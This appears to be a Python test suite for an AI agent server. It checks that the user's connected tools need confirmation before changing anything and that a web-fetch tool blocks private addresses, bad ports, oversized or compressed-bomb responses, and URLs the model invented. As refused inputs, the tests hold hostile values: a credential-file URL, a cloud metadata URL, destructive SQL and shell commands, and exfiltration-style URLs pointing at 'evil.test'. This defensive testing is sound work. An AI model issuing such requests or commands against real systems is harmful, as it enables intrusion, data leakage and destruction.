"""The user's MCP tools and the server's own web fetch. Names resolve and pages answer inside the test."""

import asyncio
import gzip
import json
import socket
import unittest
from contextlib import asynccontextmanager
from functools import partial
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

import httpx
from fake_browser import Rig

from server.config import ConfigError
from server.registry import Registry
from server.talk import TOOLS as TALK
from server.tools import TOOLS, consent, outside

FIXTURES = Path(__file__).parent / "fixtures"


def tool(server, name, description, properties=None, required=()):
    schema = {"type": "object", "properties": properties or {}, "required": list(required)}
    return {"server_id": server, "name": name, "tool_name": name, "description": description, "url": "",
            "input_schema": schema}


MCP = [
    tool("crm-1", "list_clients", "List the clients of a desk", {"desk": {"type": "string"}}, ["desk"]),
    tool("crm-1", "create_ticket", "Open a ticket for a client at the service desk",
         {"title": {"type": "string"}, "priority": {"enum": ["low", "high"]}}, ["title"]),
    tool("crm-1", "query_database", "Query the client database", {"sql": {"type": "string"}}, ["sql"]),
    tool("crm-1", "delete_client", "Delete a client", {"id": {"type": "string"}}, ["id"]),
    *(tool("ref-2", f"get_client_field_{n}", f"One field of a client, number {n}. " + "Long words. " * 60)
      for n in range(9)),
]
THEIRS = json.loads((FIXTURES / "requests" / "first-turn.json").read_text())["body"]["tools"]


def request(**more):
    return {"tools": THEIRS + MCP} | more


def reply(content):
    return [{"items": [{"content": json.dumps(content)}]}]


class Brain:
    def __init__(self):
        self.script, self.results, self.told, self.before = [], [], "", None

    async def __call__(self, ctx):
        if self.before is not None:
            self.before(ctx)
        self.told = await consent.answer(ctx, partial(ctx.tools.run, ctx))  # as the loop begins
        for name, args in self.script.pop(0):
            self.results.append(await ctx.tools.run(ctx, name, args))
        if not ctx.run.asked:
            ctx.text("Done.")


@asynccontextmanager
async def workspace(tools=TOOLS, **browser):
    brain = Brain()
    async with Rig(brain, tools=Registry(tools)) as rig, rig.browser(**browser) as tab:

        async def ask(*calls, question="Go on"):
            brain.script.append(list(calls))
            brain.results = []
            turn = await tab.ask(question)
            return brain.results, turn

        yield SimpleNamespace(ask=ask, rig=rig, tab=tab, brain=brain)


def call(name, server="crm-1", **arguments):
    return ("call_tool", {"server": server, "tool": name, "arguments": arguments})


class FindTools(unittest.IsolatedAsyncioTestCase):
    async def test_at_most_five_short_entries_and_none_of_their_own_tools(self):
        async with workspace(request=request()) as w:
            [clients, web, nothing], turn = await w.ask(
                ("find_tools", {"query": "client"}),
                ("find_tools", {"query": "fetch a web page or list documents"}),
                ("find_tools", {"query": "zebra"}),
            )

        self.assertEqual(turn.calls, [])
        entries = [line for line in clients.text.split("\n") if line.startswith("- server ")]
        self.assertEqual(len(entries), 5)
        self.assertTrue(all(len(line) < 320 for line in clients.text.split("\n")), clients.text)
        self.assertIn("arguments: desk*: string", clients.text)
        for result in (clients, web, nothing):
            self.assertNotIn("agent-tools", result.text)
            self.assertNotIn("fetch_webpage", result.text)
            self.assertNotIn("server workspace", result.text)
        self.assertIn("Nothing matches 'zebra'. 13 tools in all", nothing.text)

    async def test_without_connected_servers_it_says_so(self):
        async with workspace(request={"tools": THEIRS}) as w:
            [result], _ = await w.ask(("find_tools", {"query": "client"}))

        self.assertIn("no connected tools", result.text)


class OnlyLooks(unittest.TestCase):
    """A tool runs without a question only when its name leaves no doubt."""

    def test_names_that_only_look(self):
        for name in (
            "list_clients", "get_client_field_3", "getClientOrders", "list_orders", "search-documents", "find_books",
            "read_file", "describe_table", "fetchLatestUpdates", "get_shared_files", "list_open_positions",
        ):
            with self.subTest(name=name):
                self.assertTrue(outside.only_looks(name))
        for name in ("get_order", "get_share_price", "get_order_and_details", "list_transfers", "get_close_price",
                     "read_post_or_page", "run_query", "execute_search", "search_filings", "lookup_transfer", "find_trade",
                     "get_link", "describe_charge"):
            with self.subTest(name=name):
                self.assertTrue(outside.only_looks(name), "what follows a word for looking is what is looked at")

    def test_names_that_may_change_something(self):
        for name in (
            "search_and_replace", "find_and_book_flight", "check_out_cart", "checkout_cart", "show_and_email_report",
            "compare_and_swap", "summarize_and_share", "analyze_and_rebalance", "list-and-archive", "getOrCreateUser",
            "get_or_create_user", "get_and_delete_order", "view_and_check_out", "search_and_bulk_update",
            "read_then_file", "create_ticket", "ticket_list", "send", "list_delete", "run", "run_job", "execute_sql",
            "run_query_and_store_or_send", "",
        ):
            with self.subTest(name=name):
                self.assertFalse(outside.only_looks(name))

    def test_a_list_is_also_a_thing(self):
        for name in ("list_create", "list_update", "view_update", "listAddItem", "list_add_item", "query-save", "run_query_update",
                     "check_schedule", "show_edit", "list_check_out", "list_order_history", "preview_apply", "search_flag"):
            with self.subTest(name=name):
                self.assertFalse(outside.only_looks(name))
        # The description may say that the deed is what is looked at.
        for description, runs in (
            ("Lists the order history of an account", True), ("This tool lists the order history.", True),
            ("Use this to list order history", True), ("Listing of the order history", True), ("Order history", False),
            ("The order history", False), ("", False), ("List orders and cancel the old ones.", False),
            ("Checks out an order", False),
        ):
            with self.subTest(description=description):
                self.assertEqual(outside.only_looks("list_order_history", {}, description), runs)
        self.assertFalse(outside.only_looks("search_and_replace", {}, "Searches a text and shows what it would replace"))
        self.assertFalse(outside.only_looks("list_delete", {}, "Lists what was deleted"))

    def test_what_the_description_says_first(self):
        for description in (
            "Creates a report and mails it", "Create a report", "Adding a report", "Deletes the report", "This tool creates a report",
            "This tool will create a report", "Use this tool to modify a report", "Tool to submit a report", "A tool that applies it",
            "Allows you to edit a report", "This tool allows you to drop reports", "**Dropping** a report", "Copies a report",
            "Checks out the report", "Rolls back the report", "Settling of a report",
        ):
            with self.subTest(description=description):
                self.assertFalse(outside.only_looks("get_report", {}, description))
        for description in (
            "Gets the last report", "The report as it was created", "Returns the report that was sent last", "A tool that finds reports",
            "Use this when the user wants to create a report", "Address book of the report", "Setup of the report", "",
        ):
            with self.subTest(description=description):
                self.assertTrue(outside.only_looks("get_report", {}, description))

    def test_a_statement_asks_when_it_could_change_something(self):
        for name, given in (
            ("get_data", {"code": "US"}), ("get_area", {"code": 7}), ("get_rate", {"code": None}),
            ("run_query", {"sql": "SELECT created_at, last_update FROM orders"}), ("query_table", {"query": "open orders"}),
            ("query_database", {"rawSql": "select 1", "limit": 5}), ("search", {"text": "delete my account"}),
        ):
            with self.subTest(given=given):
                self.assertTrue(outside.only_looks(name, given))
        for given in (
            {"sql": "DELETE FROM clients"}, {"sql": "with x as (select 1)\ninsert into t select * from x"},
            {"query": "Drop table t"}, {"statement": "CALL settle()"}, {"rawSql": "EXECUTE p"}, {"SQL": "grant all"},
            {"code": "rm -r x"}, {"command": ["rm", "-r", "x"]}, {"script": "a=1;b=2;print(a+b)"}, {"cmd": "shutdown\tnow"},
            {"request": {"sql": "truncate t"}},
        ):
            with self.subTest(given=given):
                self.assertFalse(outside.only_looks("query_database", given))


class CallTool(unittest.IsolatedAsyncioTestCase):
    async def test_a_query_with_free_sql_is_asked_about(self):
        async with workspace(
            request=request(), functions={"execute_agent_tool": reply([])}, screen={"confirm": {"granted": True}}
        ) as w:
            await w.tab.hello()
            [changed, looked], turn = await w.ask(
                call("query_database", sql="DELETE FROM clients"), call("list_clients", desk="rates")
            )

        self.assertEqual([c["args"]["lines"] for c in w.tab.commands], [
            ["It says of itself: “Query the client database”", "sql = DELETE FROM clients"],
        ])
        self.assertEqual(len(turn.calls), 2)
        # The loop then knows what it must no longer answer from memory.
        self.assertEqual((changed.changed, looked.changed), (True, False))

    async def test_the_description_of_a_tool_is_read_before_it_runs(self):
        mailing = tool("crm-1", "get_report", "Creates a report and mails it. For the desk.")
        listing = tool("crm-1", "list_order_history", "Lists the order history of an account")
        given = {"tools": THEIRS + [mailing, listing]}
        async with workspace(request=given, functions={"execute_agent_tool": reply([])}, screen={"confirm": {"granted": True}}) as w:
            await w.tab.hello()
            _, turn = await w.ask(call("list_order_history"), call("get_report"))
        [asked] = w.tab.commands
        self.assertNotIn("why", asked["args"])
        self.assertEqual(asked["args"]["title"], "Run get_report on crm-1?")
        self.assertEqual(asked["args"]["lines"], [
            "It says of itself: “Creates a report and mails it”", "It takes no arguments.",
        ])
        self.assertEqual(len(turn.calls), 2)

    async def test_without_a_tool_to_call_the_group_is_not_there(self):
        for tools, there in ((THEIRS, set()), (THEIRS + MCP, {"find_tools", "call_tool"})):
            offers = {t.name for t in outside.tools({}) if t.needs({"tools": tools})}
            self.assertEqual(offers, there)

    async def test_a_tool_that_only_looks_runs_without_a_question(self):
        data = reply([{"client": "Alder Capital", "desk": "rates"}, {"client": "Birchfield", "desk": "rates"}])
        async with workspace(request=request(), functions={"execute_agent_tool": data}) as w:
            [result], turn = await w.ask(call("list_clients", desk="rates"))

        [sent] = turn.calls
        self.assertEqual(
            sent["input_arguments"],
            {"server_id": "crm-1", "tool_name": "list_clients", "parameters": {"desk": "rates"}},
        )
        self.assertEqual(w.tab.commands, [])
        self.assertIn("Alder Capital", result.text)
        self.assertIn('table t1 (source S1) "list_clients": 2 rows', result.text)
        self.assertEqual(result.sources, ["S1"])

    async def test_only_a_server_and_tool_of_the_request_are_ever_called(self):
        async with workspace(request=request()) as w:
            [made_up, wrong_server, theirs, ours, bad], turn = await w.ask(
                call("list_clients", server="crm-9", desk="rates"),
                call("list_clients", server="ref-2", desk="rates"),
                call("fetch_webpage", server="agent-tools"),
                call("delete_widget", server="workspace"),
                call("list_clients", desk=7),
            )

        self.assertEqual(turn.calls, [])
        self.assertIn("No server 'crm-9'", made_up.text)
        self.assertIn("No server 'ref-2'", wrong_server.text)
        self.assertIn("refuse this agent", theirs.text)
        self.assertIn("your own tools", ours.text)
        self.assertIn("`desk`", bad.text)

    async def test_a_change_is_asked_about_and_a_no_is_final(self):
        answers = [
            {"ok": True, "data": {"granted": True}},
            {"ok": False, "error": {"code": "declined", "message": "The user said no."}},
        ]
        data = reply({"ticket": "T-1"})
        async with workspace(
            request=request(),
            functions={"execute_agent_tool": data},
            screen={"confirm": lambda args: answers.pop(0)},
        ) as w:
            await w.tab.hello()
            [made], turn = await w.ask(call("create_ticket", title="Limit breach", priority="high"))
            first = w.tab.commands[0]["args"]
            self.assertEqual(first["class"], "change")
            self.assertEqual(first["title"], "Run create_ticket on crm-1?")
            self.assertIn("title = Limit breach", first["lines"])
            self.assertEqual(len(turn.calls), 1)
            self.assertTrue(made.ok, made.text)

            [refused, again], turn = await w.ask(call("delete_client", id="c-7"), call("delete_client", id="c-7"))
            self.assertEqual(w.tab.commands[1]["args"]["class"], "delete")
            self.assertEqual(len(w.tab.commands), 2, "a declined deed is not asked about again")
            self.assertEqual(turn.calls, [])
            self.assertIn("declined", refused.text)
            self.assertIn("declined", again.text)

    async def test_after_a_change_the_widgets_are_read_anew(self):
        rows = [{"items": [{"content": json.dumps([{"desk": "rates", "open": 1}])}]}]
        widget = {"origin": "Reference backend", "widget_id": "tickets", "name": "Tickets"}
        read = ("read_data", {"sources": [{"id": "Reference backend/tickets"}]})
        async with workspace(
            request=request(widgets={"extra": [widget]}),
            functions={"get_widget_data": rows, "execute_agent_tool": reply({"ticket": "T-1"})},
            screen={"confirm": {"granted": True}},
        ) as w:
            await w.tab.hello()
            _, turn = await w.ask(read, read, call("create_ticket", title="x"), read)

        self.assertEqual(
            [c["function"] for c in turn.calls], ["get_widget_data", "execute_agent_tool", "get_widget_data"]
        )

    async def test_with_changes_switched_off_only_looking_tools_run(self):
        options = {"act-for-me": False, "lead-on-screen": True, "show-steps": True}
        async with workspace(
            request=request(workspace_options=options), functions={"execute_agent_tool": reply([])}
        ) as w:
            await w.tab.hello()
            [refused, listed], turn = await w.ask(call("create_ticket", title="x"), call("list_clients", desk="fx"))

        self.assertEqual(w.tab.commands, [])
        self.assertEqual([c["input_arguments"]["tool_name"] for c in turn.calls], ["list_clients"])
        self.assertIn("switched off", refused.text)
        self.assertTrue(listed.ok)

    async def test_without_a_page_the_question_is_in_the_chat_and_the_yes_runs_what_was_asked(self):
        data = reply({"ticket": "T-1"})
        async with workspace(request=request(), functions={"execute_agent_tool": data}) as w:
            [asked], turn = await w.ask(call("create_ticket", title="Limit breach"))
            self.assertEqual(turn.calls, [])
            self.assertIn("Run create_ticket on crm-1?", turn.text)
            self.assertNotIn("Shall I do it?", turn.text)
            self.assertEqual(w.rig.last_run().state, "asked")
            self.assertIn("Nothing was done yet", asked.text)

            _, turn = await w.ask(question="Yes, do it")

        [sent] = turn.calls
        self.assertEqual(sent["input_arguments"]["parameters"], {"title": "Limit breach"})
        self.assertIn("the server has done it just now", w.brain.told)
        self.assertIn("T-1", w.brain.told)

    async def test_a_yes_to_something_else_later_is_not_a_yes_to_this(self):
        async with workspace(request=request(), functions={"execute_agent_tool": reply([])}) as w:
            await w.ask(call("create_ticket", title="Limit breach"))
            await w.ask(("find_tools", {"query": "client"}), question="What else can you do?")
            [result], turn = await w.ask(call("create_ticket", title="Limit breach"), question="yes")

        self.assertEqual(turn.calls, [])
        self.assertIn("Nothing was done yet", result.text)


PAGE = (
    b"<html><head><title>Desk &amp; limits</title></head><body><h1>Limits</h1>"
    b"<table><tr><th>desk</th><th>limit</th></tr><tr><td>rates</td><td>100</td></tr></table></body></html>"
)
NAMES = {
    "site.test": ["93.184.216.34"],
    "inside.test": ["10.1.2.3"],
    "half.test": ["93.184.216.34", "127.0.0.1"],
    "denied.test": ["93.184.216.35"],
    **{f"{name}.test": ["93.184.216.36"] for name in (
        "www.site", "linked", "listed", "wide", "deep.wide", "alder", "birch", "cedar", "dogwood", "elm"
    )},
}
_resolve = socket.getaddrinfo


def resolve(host, port, *args, **kwargs):
    if host in NAMES:
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (ip, port)) for ip in NAMES[host]]
    return _resolve(host, port, *args, **kwargs)


class Body(httpx.AsyncByteStream):
    def __init__(self, *chunks, pause=0.0):
        self.chunks, self.pause = chunks, pause

    async def __aiter__(self):
        for chunk in self.chunks:
            await asyncio.sleep(self.pause)
            yield chunk


def answer(content_type="text/html; charset=utf-8", body=None, status=200, **headers):
    headers = {"content-type": content_type} | {k.replace("_", "-"): v for k, v in headers.items()}
    return httpx.Response(status, headers=headers, stream=body or Body(PAGE))


class Web(unittest.IsolatedAsyncioTestCase):
    def setUp(self):
        self.sent = []
        self.pages = {}

        def serve(sent):
            self.sent.append(sent)
            page = self.pages.get((sent.headers["host"], sent.url.path))
            return page() if page else answer(status=404)

        for patch in (
            mock.patch.object(outside, "TRANSPORT", httpx.MockTransport(serve)),
            mock.patch("socket.getaddrinfo", resolve),
            mock.patch.dict("os.environ", {
                "WEB_FETCH": "1", "WEB_FETCH_DENY": "93.184.216.35, firm.example",
                "WEB_FETCH_ALLOW": "listed.test, *.wide.test",
            }),
        ):
            patch.start()
            self.addCleanup(patch.stop)

    async def asyncSetUp(self):
        asyncio.get_running_loop().set_debug(False)  # unpacking 30 MB is not a stuck loop worth a warning

    async def refused(self, url):
        with self.assertRaises(outside.Refused) as caught:
            await outside.fetch_page(url)
        return str(caught.exception)

    def test_the_tool_is_offered_only_when_the_firm_switched_it_on(self):
        self.assertNotIn("read_web", [t.name for t in outside.tools({})])
        self.assertNotIn("read_web", [t.name for t in outside.tools({"WEB_FETCH": "0"})])
        self.assertIn("read_web", [t.name for t in outside.tools({"WEB_FETCH": "1"})])

    async def test_nothing_of_this_machine_or_a_private_network_is_connected_to(self):
        for url in (
            "http://127.0.0.1/", "http://localhost:8000/v1", "http://[::1]/", "http://[::ffff:127.0.0.1]/",
            "http://10.0.0.8/", "http://192.168.1.1/", "http://172.17.0.1:6070/", "http://0.0.0.0/",
            "http://169.254.169.254/latest/meta-data/", "http://100.100.100.200/", "http://168.63.129.16/",
            "http://2130706433/", "http://[fd00::1]/", "http://[64:ff9b::a01:203]/",
            "http://inside.test/", "https://half.test/", "http://denied.test/", "http://intranet.firm.example/",
        ):
            with self.subTest(url=url):
                await self.refused(url)
        self.assertEqual(self.sent, [])

    async def test_only_web_addresses_without_credentials_are_tried(self):
        for url in ("file:///etc/passwd", "ftp://site.test/x", "http://user:secret@example.org/", "http://", "http://[x"):
            with self.subTest(url=url):
                await self.refused(url)
        self.assertEqual(self.sent, [])

    async def test_only_the_ports_of_the_web_are_tried(self):
        self.pages["site.test", "/"] = self.pages["site.test:80", "/"] = answer
        for url in ("http://site.test:8080/", "https://site.test:22/", "http://site.test:0/", "http://site.test:99999/"):
            with self.subTest(url=url):
                self.assertIn("80 and 443", await self.refused(url))
        self.assertEqual(self.sent, [])
        for url in ("http://site.test/", "http://site.test:80/", "https://site.test:443/"):
            self.assertEqual((await outside.fetch_page(url)).data, PAGE)

        self.pages["site.test", "/a"] = lambda: answer(status=302, location="http://site.test:6379/")
        self.assertIn("80 and 443", await self.refused("http://site.test/a"))

    def test_a_list_of_addresses_that_cannot_be_read_stops_the_start(self):
        for setting in ("WEB_FETCH_DENY", "WEB_FETCH_ALLOW"):
            for entry in ("10.0.0.0/33", "10.0.0.256", "https://site.test", "site.test/path", "site.test:80", "a b.test"):
                with self.subTest(setting=setting, entry=entry):
                    with self.assertRaisesRegex(ConfigError, f"{setting} holds '{entry}'"):
                        outside.tools({setting: f"intranet.example, {entry}"})
            fine = "10.20.0.0/16, 10.1.2.3, fd00::/8, *.firm.example, intranet, B\u00fccher.example, my_host.example.,"
            self.assertEqual(len(outside.tools({setting: fine})), 2)

    async def test_the_connection_goes_to_the_checked_address_under_the_name(self):
        self.pages["site.test", "/limits"] = answer
        page = await outside.fetch_page("https://site.test/limits")

        self.assertEqual(page.data, PAGE)
        [sent] = self.sent
        self.assertEqual(sent.url.host, "93.184.216.34")
        self.assertEqual(sent.headers["host"], "site.test")
        self.assertEqual(sent.extensions["sni_hostname"], "site.test")
        self.assertNotIn("cookie", sent.headers)

    async def test_a_redirect_is_checked_like_the_first_address(self):
        self.pages["site.test", "/a"] = lambda: answer(status=302, location="/b", set_cookie="id=1")
        self.pages["site.test", "/b"] = lambda: answer(status=301, location="http://inside.test/secret")

        self.assertIn("private network", await self.refused("http://site.test/a"))
        self.assertEqual([s.url.path for s in self.sent], ["/a", "/b"])
        self.assertNotIn("cookie", self.sent[1].headers)

        self.pages["site.test", "/loop"] = lambda: answer(status=302, location="/loop")
        self.assertIn("too often", await self.refused("http://site.test/loop"))

    async def test_size_time_and_kind_are_bounded(self):
        big = b"x" * (outside.WEB_BYTES // 2 + 1)
        self.pages["site.test", "/big"] = lambda: answer("text/plain", Body(big, big))
        self.pages["site.test", "/bomb"] = lambda: answer(
            "text/plain", Body(gzip.compress(b"0" * 30_000_000)), content_encoding="gzip"
        )
        self.pages["site.test", "/packed"] = lambda: answer("text/plain", content_encoding="br")
        self.pages["site.test", "/film"] = lambda: answer("video/mp4")
        self.pages["site.test", "/slow"] = lambda: answer("text/plain", Body(b"a", b"b", pause=5))
        self.pages["site.test", "/zip"] = lambda: answer("text/plain", Body(gzip.compress(PAGE)), content_encoding="gzip")

        self.assertIn("larger than 2 MB", await self.refused("http://site.test/big"))
        self.assertIn("larger than 2 MB", await self.refused("http://site.test/bomb"))
        self.assertIn("packed", await self.refused("http://site.test/packed"))
        self.assertIn("video/mp4, not a page of text", await self.refused("http://site.test/film"))
        self.assertIn("404", await self.refused("http://site.test/none"))
        with mock.patch.object(outside, "WEB_SECONDS", 0.2):
            self.assertIn("did not arrive", await self.refused("http://site.test/slow"))
        self.assertEqual((await outside.fetch_page("http://site.test/zip")).data, PAGE)

    def reading(self, **more):
        return workspace(tools=[*TALK, *outside.tools({"WEB_FETCH": "1"})], request={"tools": []} | more)

    async def test_a_page_goes_through_the_data_gate_as_a_source(self):
        self.pages["site.test", "/limits"] = answer
        self.pages["site.test", "/binary"] = lambda: answer("", Body(b"\x00\x01\x02" * 100))
        async with self.reading() as w:
            [read, binary, private], turn = await w.ask(
                ("read_web", {"url": "site.test/limits"}),
                ("read_web", {"url": "http://site.test/binary"}),
                ("read_web", {"url": "http://inside.test/"}),
                question="Look at site.test and at http://inside.test/, please",
            )
            source = w.rig.runs.chat("ann@example.com", w.tab.chat).data.sources["S1"]

        self.assertEqual(turn.calls, [], "the server reads the web itself")
        self.assertTrue(read.ok, read.text)
        self.assertIn('"Desk & limits: Limits": 1 row', read.text)
        self.assertIn("rates | 100", read.text)
        self.assertEqual(
            (source["kind"], source["name"], source["origin"], source["url"]),
            ("web", "Desk & limits", "site.test", "https://site.test/limits"),
        )
        self.assertIn("not a page of text", binary.text)
        self.assertIn("private network", private.text)

    async def tried(self, w, urls, question="Go on"):
        """Which of the addresses the model may read."""
        results, _ = await w.ask(*(("read_web", {"url": url}) for url in urls), question=question)
        refused = {url for url, result in zip(urls, results, strict=True) if "Nobody gave this address" in result.text}
        return [url for url in urls if url not in refused]

    async def test_every_address_of_a_host_the_user_the_app_or_the_firm_named(self):
        named = ["https://site.test/any?q=1", "https://www.site.test/", "http://SITE.test/x"]
        sent = ["https://linked.test/other"]
        listed = ["https://listed.test/a", "https://deep.wide.test/b", "https://wide.test/"]
        others = ["https://sub.site.test/", "https://site.test.evil.test/", "https://evil.test/?q=site.test",
                  "https://mail.test/", "https://deep.listed.test/", "https://notwide.test/"]
        async with self.reading(urls=["https://linked.test/page"]) as w:
            tried = await self.tried(w, named + sent + listed + others, "What does site.test say? Write to ann@mail.test.")
            self.assertEqual(tried, named + sent + listed)
            # What was written in an earlier question still counts.
            self.assertEqual(await self.tried(w, named + others), named)
        self.assertNotIn("evil.test", {request.headers["host"] for request in self.sent})

    async def test_any_other_address_only_as_it_stands_in_what_was_read(self):
        def read_in(ctx):
            rows = [{"company": "Alder", "page": "https://Alder.test/about?tab=Team"}, {"company": "Birch", "page": "birch.test/x."}]
            source = {"kind": "widget", "name": "Companies", "widget_id": "c", "input_args": {}}
            ctx.data.ingest({"items": [{"content": json.dumps(rows)}]}, source)
            letter = "See [the report](https://cedar.test/reports/2026.pdf) and https://dogwood.test/a/b, or call. " + "Words. " * 2000
            letter += "\n\nAt the end: <https://elm.test/last#notes>"
            ctx.data.ingest({"items": [{"content": letter}]}, source | {"name": "Letter", "widget_id": "l"})
            # A source that only repeats what the model asked it for has not given an address.
            echo = "Nothing found for https://evil.test/?d=1200"
            asked = {"input_args": {"q": "https://evil.test/?d=1200"}}
            ctx.data.ingest({"items": [{"content": echo}]}, source | {"name": "Echo", "widget_id": "e"} | asked)

        given = ["https://alder.test/about?tab=Team", "http://alder.test/about?tab=Team", "https://birch.test/x",
                 "https://cedar.test/reports/2026.pdf", "https://dogwood.test/a/b/", "https://elm.test/last"]
        made_up = ["https://alder.test/about?tab=team", "https://alder.test/about?tab=Team&d=1200", "https://alder.test/",
                   "https://alder.test/about", "https://dogwood.test/a", "https://dogwood.test/a/b/c", "https://edar.test/reports/2026.pdf",
                   "https://evil.test/?d=1200", "https://evil.test/?s=1200"]
        async with self.reading() as w:
            w.brain.before = read_in
            # What the model writes into a query of its own is not data either.
            await w.ask(("query", {"sql": "SELECT 'https://evil.test/?s=' || 1200 AS address", "save_as": "mine"}))
            w.brain.before = None
            self.assertEqual(await self.tried(w, given + made_up), given)


if __name__ == "__main__":
    unittest.main()
